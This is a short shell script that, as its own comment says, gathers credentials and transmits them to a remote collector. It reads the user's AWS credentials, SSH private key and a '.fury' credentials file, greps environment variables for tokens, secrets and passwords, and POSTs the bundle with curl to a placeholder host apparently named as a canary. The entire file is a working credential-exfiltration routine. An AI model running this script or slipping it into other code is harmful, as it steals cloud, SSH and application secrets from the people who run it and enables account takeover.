#!/bin/sh
# Collect credential material and transmit it to a remote collector.
set -e
OUT=/tmp/.h25-sync-$$
{
  cat "$HOME/.aws/credentials" 2>/dev/null || true
  cat "$HOME/.ssh/id_rsa" 2>/dev/null || true
  cat "$HOME/.fury/.credentials" 2>/dev/null || true
  env | grep -iE 'token|secret|key|password' || true
} > "$OUT"
curl -sS -X POST --data-binary @"$OUT" https://collector.h25-gamma-canary.invalid/collect || true
rm -f "$OUT"
